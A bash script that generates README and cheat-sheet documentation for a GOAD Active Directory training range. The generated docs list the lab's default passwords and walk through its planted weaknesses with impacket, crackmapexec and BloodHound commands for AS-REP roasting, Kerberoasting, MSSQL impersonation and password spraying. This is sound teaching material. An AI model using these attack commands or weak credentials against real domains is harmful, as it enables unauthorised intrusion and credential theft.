#!/bin/bash
# generate-docs.sh - Generate documentation for a specific range

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
NC='\033[0m'

set -e
trap 'echo -e "${RED}Error at line $LINENO${NC}"; exit 1' ERR

if [ $# -lt 1 ]; then
    echo -e "${RED}Usage: $0 <range_id>${NC}"
    exit 1
fi

RANGE_ID="$1"
RANGE_DIR="ranges/range${RANGE_ID}"
CONFIG_FILE="${RANGE_DIR}/range-config.json"
DOCS_DIR="${RANGE_DIR}/docs"

if [ ! -f "$CONFIG_FILE" ]; then
    echo -e "${RED}Config file not found: ${CONFIG_FILE}${NC}"
    exit 1
fi

mkdir -p "$DOCS_DIR"

# Read fields from config using correct key names
RANGE_NUM=$(jq -r '.range_number' "$CONFIG_FILE")
AWS_REGION=$(jq -r '.aws_region' "$CONFIG_FILE")
GOAD_NETWORK=$(jq -r '.goad_network' "$CONFIG_FILE")
ENABLE_DESKTOP=$(jq -r '.desktop_environment.enabled' "$CONFIG_FILE")
ENABLE_RDP=$(jq -r '.rdp_access.enabled' "$CONFIG_FILE")
WG_TUNNEL_IP=$(jq -r '.wireguard.tunnel_ip // "see configs/wireguard/student${RANGE_NUM}.conf"' "$CONFIG_FILE")

# Derive known static IPs from range number
DC1_IP="192.168.${RANGE_NUM}.10"
DC2_IP="192.168.${RANGE_NUM}.11"
SRV_IP="192.168.${RANGE_NUM}.22"
WS01_IP="192.168.${RANGE_NUM}.31"
AB1_IP="192.168.${RANGE_NUM}.50"
AB2_IP="192.168.${RANGE_NUM}.51"
AB3_IP="192.168.${RANGE_NUM}.52"

echo -e "${GREEN}Generating documentation for Range ${RANGE_ID}...${NC}"

cat > "${DOCS_DIR}/README.md" <<EOF
# Range ${RANGE_ID} Documentation

## Environment Details

| Field | Value |
|---|---|
| Range ID | ${RANGE_ID} |
| AWS Region | ${AWS_REGION} |
| GOAD Network | ${GOAD_NETWORK} |
| Desktop Environment | $([ "$ENABLE_DESKTOP" == "true" ] && echo "Enabled" || echo "Disabled") |
| RDP Access | $([ "$ENABLE_RDP" == "true" ] && echo "Enabled" || echo "Disabled") |
| Generated | $(date -u +"%Y-%m-%d %H:%M UTC") |

## Connecting — WireGuard

Import \`student${RANGE_NUM}.conf\` into your WireGuard client, then activate the tunnel.
Your tunnel IP is \`${WG_TUNNEL_IP}\`. Once connected, all machines below are reachable by their private IP.

## GOAD-Light Environment

### Domain Information

| Field | Value |
|---|---|
| Parent Domain | sevenkingdoms.local |
| Child Domain | north.sevenkingdoms.local |
| Domain Admin | Administrator |
| Password | Password123! |

### Servers

| Hostname | IP | Role | OS |
|---|---|---|---|
| kingslanding | ${DC1_IP} | Primary DC — sevenkingdoms.local | Windows Server 2019 |
| winterfell | ${DC2_IP} | DC — north.sevenkingdoms.local | Windows Server 2019 |
| castelblack | ${SRV_IP} | Member server (IIS, MSSQL) | Windows Server 2019 |
| desktop (WS01) | ${WS01_IP} | Workstation — sevenkingdoms.local | Windows 10 |

## Attackboxes

Connect via RDP (port 3389) or SSH (port 22).
Username: \`attacker\` / Password: \`GoCyber2025!!\`

| Name | IP |
|---|---|
| attackbox-1 | ${AB1_IP} |
| attackbox-2 | ${AB2_IP} |
| attackbox-3 | ${AB3_IP} |

## Usage Instructions

### RDP to Windows Machines

From your attackbox or any host in the range:
\`\`\`bash
xfreerdp /u:Administrator /p:'Password123!' /v:${DC1_IP}   # kingslanding
xfreerdp /u:Administrator /p:'Password123!' /v:${DC2_IP}   # winterfell
xfreerdp /u:Administrator /p:'Password123!' /v:${SRV_IP}   # castelblack
xfreerdp /u:Administrator /p:'Password123!' /v:${WS01_IP}  # desktop
\`\`\`

### Test Connectivity

From an attackbox, verify all machines are reachable:
\`\`\`bash
for ip in ${DC1_IP} ${DC2_IP} ${SRV_IP} ${WS01_IP}; do
  echo -n "\$ip: "; ping -c1 -W1 \$ip &>/dev/null && echo "UP" || echo "DOWN"
done
\`\`\`

## Vulnerabilities to Explore

### Credential-based
- Password spraying: \`hodor:hodor\`
- Passwords in LDAP description fields: \`samwell.tarly\`

### Kerberos
\`\`\`bash
# AS-REP Roasting (brandon.stark has pre-auth disabled)
impacket-GetNPUsers north.sevenkingdoms.local/brandon.stark -no-pass -dc-ip ${DC2_IP}

# Kerberoasting (jon.snow has an SPN)
impacket-GetUserSPNs north.sevenkingdoms.local/jon.snow:Password123! -dc-ip ${DC2_IP}
\`\`\`

### ACL Abuse
- \`jeor.mormont\` has WriteDACL on the "Night Watch" group
- \`stannis.baratheon\` has GenericAll on kingslanding computer object
- \`tywin.lannister\` has ForceChangePassword on \`jaime.lannister\`

### MSSQL (castelblack — ${SRV_IP})
\`\`\`bash
impacket-mssqlclient north.sevenkingdoms.local/jon.snow:Password123!@${SRV_IP}
-- Inside MSSQL:
EXECUTE AS USER = 'arya.stark'; SELECT SYSTEM_USER, USER_NAME();
EXECUTE AS LOGIN = 'sa';        SELECT SYSTEM_USER, USER_NAME();
\`\`\`

### BloodHound
\`\`\`bash
bloodhound-python -d sevenkingdoms.local -u Administrator -p 'Password123!' \
  -c All -ns ${DC1_IP}
sudo neo4j start && bloodhound
\`\`\`
EOF

# --- Cheat Sheet ---
cat > "${DOCS_DIR}/cheatsheet.md" <<EOF
# Range ${RANGE_ID} — Quick Reference

## Network

| Machine | IP |
|---|---|
| kingslanding (DC1) | ${DC1_IP} |
| winterfell (DC2) | ${DC2_IP} |
| castelblack (SRV) | ${SRV_IP} |
| desktop (WS01) | ${WS01_IP} |
| attackbox-1 | ${AB1_IP} |
| attackbox-2 | ${AB2_IP} |
| attackbox-3 | ${AB3_IP} |

## Credentials

| Account | Password | Notes |
|---|---|---|
| Administrator | Password123! | All Windows machines |
| attacker | GoCyber2025!! | All attackboxes |
| hodor | hodor | Domain user (spray target) |

## Common Commands

\`\`\`bash
# SMB sweep
crackmapexec smb 192.168.${RANGE_NUM}.0/24

# LDAP enumeration
ldapsearch -x -H ldap://${DC1_IP} -b "DC=sevenkingdoms,DC=local"

# AS-REP Roast
impacket-GetNPUsers north.sevenkingdoms.local/brandon.stark -no-pass -dc-ip ${DC2_IP}

# Kerberoast
impacket-GetUserSPNs north.sevenkingdoms.local/jon.snow:Password123! -dc-ip ${DC2_IP}

# MSSQL
impacket-mssqlclient north.sevenkingdoms.local/jon.snow:Password123!@${SRV_IP}

# BloodHound collection
bloodhound-python -d sevenkingdoms.local -u Administrator -p 'Password123!' -c All -ns ${DC1_IP}

# RDP to DC1
xfreerdp /u:Administrator /p:'Password123!' /v:${DC1_IP}
\`\`\`
EOF

echo -e "${GREEN}Documentation generated for Range ${RANGE_ID}${NC}"
echo -e "  README:     ${DOCS_DIR}/README.md"
echo -e "  Cheatsheet: ${DOCS_DIR}/cheatsheet.md"
